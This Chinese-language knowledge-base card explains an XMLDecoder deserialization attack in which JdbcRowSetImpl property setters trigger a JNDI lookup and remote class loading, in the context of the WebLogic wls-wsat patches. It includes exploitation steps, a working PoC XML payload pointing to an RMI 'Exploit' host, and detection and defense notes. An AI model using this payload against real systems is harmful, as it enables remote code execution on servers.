---
id: web-java-deserialization-xmldecoder-jdbcrowset-property-setter-jndi
title: XMLDecoder 属性 setter 触发 JNDI：void class=com.sun.rowset.JdbcRowSetImpl 设 dataSourceName 与 autoCommit，setAutoCommit→connect()→InitialContext.lookup 触发远程类加载
type: scenario
domain: web
path: web/java/deserialization
technique: xmldecoder-jdbcrowset-property-setter-jndi
tags:
- java
- deserialization
- xmldecoder
- jdbcrowset
- jndi
- rmi
- setter
- jndi-injection
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1489
  verified_at: '2026-12-21T23:00:37+08:00'
  notes: 已对照原文全文与 4 张截图（01.png=Burp 抓包 POST /wls-wsat/CoordinatorPortType 的 WorkContext XMLDecoder payload 与 500 响应栈含 XMLDecoder.readObject/WorkContextXmlInputAdapter.readUTF/WorkContextServerTube，02-04.png=调试调用栈）核对：XMLDecoder <void class=com.sun.rowset.JdbcRowSetImpl> + <void property=dataSourceName>rmi://localhost:1099/Exploit + <void property=autoCommit>true 测试用例与原文逐字一致；原文机制说明（先实例化、再调 setter、调完 setAutoCommit 就按 dataSourceName 远程加载类初始化）与卡片一致；卡片补充的 JdbcRowSetImpl.connect→InitialContext.lookup 属该类标准实现；与补丁的关系（3506 仅拦 object、void class/property 不在拦截范围；10271 把 void 限制为仅 index 后失效）按原文所附两版 validate 代码推断，属合理推演。原文未给该 JNDI 用例的执行结果截图，confidence=medium 合理；原文未给受影响版本，未设 affected_versions 合理。dedup 仅命中自身，related 为 jYAML/Fastjson/SnakeYAML/XStream/ROME/Tomcat Digester/2019-2729 等不同入口；与既有 wls-wsat 卡（web-java-component-weblogic-workcontext-xmldecoder-cve-2017-10271）入口同但 payload/机制不同（ProcessBuilder 直执行 vs JdbcRowSetImpl 属性 setter→JNDI），--force 合理。wls-wsat 主链草稿 dedup duplicate（cos 0.9659）与既有 verified 卡重复，reject
    合理。未在本机复现。
url: /docs/web/java/deserialization/web-java-deserialization-xmldecoder-jdbcrowset-property-setter-jndi/
draft: false
kb_aliases:
- XMLDecoder JNDI
- XMLDecoder JdbcRowSetImpl
- JdbcRowSetImpl 属性 setter JNDI
- void property dataSourceName
- autoCommit 触发 JNDI
- XMLDecoder 执行代码测试用例
---

## 一句话结论

XMLDecoder 的 Bean XML 不只用来调 `ProcessBuilder`：用 `<void class="com.sun.rowset.JdbcRowSetImpl">` 构造该对象，再用 `<void property="dataSourceName">` 设成 `rmi://攻击者/Exploit`、`<void property="autoCommit"><boolean>true</boolean>` 触发 `setAutoCommit()`；`JdbcRowSetImpl.connect()` 会用 `InitialContext.lookup(dataSourceName)` 发起 JNDI 请求，让目标加载攻击者的远程类（或接后续 JNDI 利用链）实现代码执行。在 wls-wsat 的 XMLDecoder 入口上，这种 `<void class>`/`<void property>` 写法也是 CVE-2017-3506 补丁（只拦 `<object>`）之后仍然可用的"执行代码"路径。

## 原理

- **XMLDecoder 语义**：`java.beans.XMLDecoder.readObject()` 把 XML 当作"对象构造 + 方法调用脚本"执行：`<void class="X">`（或 `<object class="X">`）按类名实例化；在对象体内 `<void property="p">` 调当前对象的 setter `setP(参数)`；`<void method="m">` 调方法；`<string>`、`<boolean>` 提供参数。
- **JdbcRowSetImpl 的 setter 副作用**：`com.sun.rowset.JdbcRowSetImpl` 是 JDK 自带的 `javax.sql.rowset` 实现，有 `setDataSourceName(String)` 与 `setAutoCommit(boolean)`。当内部连接 `conn` 未建立时，`setAutoCommit` 会调用 `connect()`，而 `connect()` 会 `new InitialContext().lookup(getDataSourceName())`。所以 XMLDecoder 按顺序设置 `dataSourceName` 再设置 `autoCommit`，就等价于执行了一次 JNDI lookup。
- **远程类加载**：`dataSourceName` 指向攻击者的 RMI/LDAP 服务（原文示例 `rmi://localhost:1099/Exploit`、`java version="1.8.0_131"`）；在允许 remote codebase 的 JDK 上（JDK 8u191 之前默认允许），服务返回的 Reference/ObjectFactory 使目标加载远程类并执行。高版本 JDK 关闭远程加载后需换本地 factory gadget。
- **为什么原文把它作为测试用例**：原文称"为什么 XMLDecoder 在解析的过程中能执行代码呢"——先由 XMLDecoder 生成 JdbcRowSetImpl 实例，再调用 setter 初始化属性，调完 `setAutoCommit` 就按 `dataSourceName` 去远程加载一个类初始化；作者并评论这种写法变种多、比 XStream 远程执行的要求还低。
- **与补丁的关系**：CVE-2017-3506 的 validate 只拦 `<object>`；该 payload 用的是 `<void class>` 和 `<void property>`，属性只有 property，不在拦截范围。CVE-2017-10271 补丁要求 `<void>` 只能带 `index` 属性后，`<void class>`/`<void property>` 才被拦住。

## 触发条件

- 存在 XMLDecoder 反序列化入口：如 WebLogic wls-wsat WorkContext 头（CVE-2017-3506 场景）或任何用 `java.beans.XMLDecoder` 解析不可信 XML 的业务。
- 目标 classpath 有 `com.sun.rowset.JdbcRowSetImpl`（JDK 自带）。
- 目标能出网到攻击者的 RMI/LDAP 服务；需要远程类加载时目标 JDK 允许 remote codebase，否则要换成不依赖远程加载的 JNDI 利用。

## 利用步骤

1. 构造 XMLDecoder Bean XML：顶层 `<java version="1.8.0_131" class="java.beans.XMLDecoder">`，内含 `<void class="com.sun.rowset.JdbcRowSetImpl">`。
2. 对象体内依次放 `<void property="dataSourceName"><string>rmi://攻击者:1099/Exploit</string></void>` 与 `<void property="autoCommit"><boolean>true</boolean></void>`。
3. 把这段 XML 放进 XMLDecoder 必经的入口（原文场景为 wls-wsat SOAP `<work:WorkContext>` 头；也可是应用自己的 XMLDecoder 输入）。
4. 攻击者起 RMI/LDAP 服务，返回含 ObjectFactory 的 Reference（或序列化数据）；目标 lookup 后加载远程类，触发代码执行。
5. 若远程加载被 JDK 版本限制，改接本地 JNDI gadget。

## PoC

```xml
<java version="1.8.0_131" class="java.beans.XMLDecoder">
    <void class="com.sun.rowset.JdbcRowSetImpl">
    <void property="dataSourceName">
        <string>rmi://localhost:1099/Exploit</string>
    </void>
    <void property="autoCommit">
        <boolean>true</boolean>
    </void>
    </void>
</java>
```

（原文说明：先由 XMLDecoder 生成 JdbcRowSetImpl 实例，再调用其 set 方法初始化属性；当调用完 setAutoCommit 时，会根据 dataSourceName 的值去远程加载一个类初始化。）

## 变体与关联

- 变体：外层用 `<object class="com.sun.rowset.JdbcRowSetImpl">`（CVE-2017-3506 补丁前）或 `<new class=...>`；`dataSourceName` 换 `ldap://`；同类"setter 自带 connect/lookup 副作用"的类可替换（如数据源类等）。
- 关联：[[web-java-deser-jyaml-jdbcrowset-jndi-tag]]（jYAML 的 !JdbcRowSetImpl JNDI）、[[web-java-deser-snakeyaml-jndi-setter-gadget-inventory]]（SnakeYAML setter JNDI 清单）、[[web-java-deser-fastjson-jdbc-rowset]]（Fastjson JdbcRowSetImpl JNDI）、[[web-java-component-weblogic-workcontext-xmldecoder-cve-2017-10271]]（XMLDecoder/WorkContext 入口与 ProcessBuilder 直达命令执行版本）、[[web-java-deserialization-hutool-xmldecoder-java-dot-blacklist-jndi-length-bypass]]（Hutool XMLDecoder 被 java. 黑名单挡后改走 JNDI）。
- 边界：CVE-2017-10271 补丁把 void 限制为仅 index 属性后，`<void class>`/`<void property>` 被拦截，该写法失效；目标不出网或 JDK 禁止远程 codebase 时，需要换本地 JNDI 利用。

## 检测与防御

- 检测：XMLDecoder 输入中出现 `com.sun.rowset.JdbcRowSetImpl`、`dataSourceName`、`autoCommit`、`void property=`、`java.beans.XMLDecoder`；进程外连 RMI(1099)/LDAP(389/1389) 的异常流量。
- 防御：不要用 XMLDecoder 解析不可信 XML（换 SAX/JAXB 等只做数据绑定的解析器）；升级 WebLogic 的 CVE-2017-10271 补丁；升级 JDK 关闭远程 codebase 并限制出站目录服务访问。
